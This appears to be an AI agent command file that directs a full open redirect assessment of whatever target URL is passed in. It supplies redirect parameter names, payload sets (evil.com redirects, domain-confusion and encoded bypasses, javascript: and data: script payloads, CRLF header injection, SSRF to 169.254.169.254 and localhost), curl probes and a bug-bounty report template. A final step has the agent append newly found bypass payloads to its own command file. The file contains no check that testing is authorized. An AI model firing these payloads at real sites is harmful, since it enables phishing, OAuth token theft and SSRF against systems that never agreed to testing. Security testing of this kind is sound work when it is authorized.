# Open Redirect

Target: $ARGUMENTS

Execute a full Open Redirect assessment. Only confirmed findings get reported.

---

## Phase 1 — Normalize Target & Resolve Output

Load configuration:
  Read config.json from the project root: ./.claude/config.json
  If missing or unreadable, use built-in defaults:
  - reportDir         = ./reports
  - reportFormat      = md
  - subfolderByDomain = true

Set:
- SKILL_NAME    = "open-redirect"
- TARGET_URL    = $ARGUMENTS
- TARGET_DOMAIN = host extracted from TARGET_URL
- REPORT_BASE   = config.reportDir   # relative paths resolve against project root
- REPORT_DIR    = subfolderByDomain ? {REPORT_BASE}/{TARGET_DOMAIN} : {REPORT_BASE}
- REPORT_FILE   = {REPORT_DIR}/{SKILL_NAME}.{config.reportFormat}

Ensure REPORT_DIR exists (create recursively if missing).
Echo the resolved REPORT_FILE path before writing.

---

## Phase 2 — Discovery

Find parameters that control redirect destinations:
```
redirect, redirect_uri, redirect_url, return, return_url, returnTo,
next, url, to, dest, destination, go, goto, forward, continue,
back, redir, r, u, link, target, ref, location, successUrl,
failureUrl, login_redirect, post_login_redirect, callback, out
```

Common locations:
- Login/logout pages: ?next=, ?redirect=, ?returnTo=
- OAuth callback: ?redirect_uri=
- Post-payment redirect
- Error pages with redirect
- SSO flows

---

## Phase 3 — Attack

### Payload Set A — Basic External Redirect
```
https://evil.com
//evil.com
//evil.com/
///evil.com
////evil.com
```

### Payload Set B — Bypass with Target Domain
```
https://evil.com/https://target.com
https://target.com.evil.com
https://target.com@evil.com
https://evil.com?target.com
https://evil.com#target.com
```

### Payload Set C — Protocol Bypass
```
javascript:alert(1)
data:text/html,<script>alert(1)</script>
//\evil.com
\/\/evil.com
/\/evil.com
```

### Payload Set D — Encoded Bypass
```
%2F%2Fevil.com
%68%74%74%70%73%3A%2F%2Fevil.com
https:%2F%2Fevil.com
https://%5C%5Cevil.com
%0D%0ALocation:https://evil.com
```

### Payload Set E — Chained with SSRF
```
http://169.254.169.254/
http://localhost/admin
```

### Curl Testing
```bash
# Check for redirect to external domain:
curl -s -I "https://target.com/login?next=https://evil.com" | grep -i "location:"

# Check for 302/301 to attacker domain:
curl -s -o /dev/null -w "%{redirect_url}" "https://target.com/logout?return=https://evil.com"
```

---

## Phase 4 — Confirm

Confirmed only if:
- Response is 301/302/303/307/308 with Location: pointing to external domain
- OR JavaScript redirect to external domain visible in response body
- Must actually redirect outside target.com domain

---

## Phase 5 — Report

No confirmed findings: print "No confirmed Open Redirect on {TARGET_DOMAIN}" and stop.

Write to REPORT_FILE:

```markdown
# Open Redirect — {TARGET_DOMAIN}

**Date:** {today}
**Severity:** {H1 scale} | CVSS v3: {score} ({vector})

## Summary
{Parameter, redirect destination, chaining potential}

## Vulnerable Endpoint
{Full URL with payload}

## Proof of Concept

### URL
```
{full URL with payload that triggers redirect}
```

### Curl Command
```bash
curl -s -I "{url}" | grep -i location
```

### Raw HTTP Request
```
{full request}
```

### Response Evidence
```
HTTP/1.1 302 Found
Location: https://evil.com
```

## Impact
{Concrete — phishing via trusted domain, OAuth token theft via redirect_uri, SSRF chaining}

## Severity Rationale
- H1 Scale: {rating}
- CVSS v3: {vector} — Score: {score}

## Remediation
Validate redirect destinations against an allowlist of permitted domains. Reject any URL not matching expected patterns. Use relative paths instead of absolute URLs where possible.
```

---

## Phase 6 — Self-Update

Append new confirmed bypass payloads to C:\Users\Harikrishna_Valugond\.claude\commands\open-redirect.md.
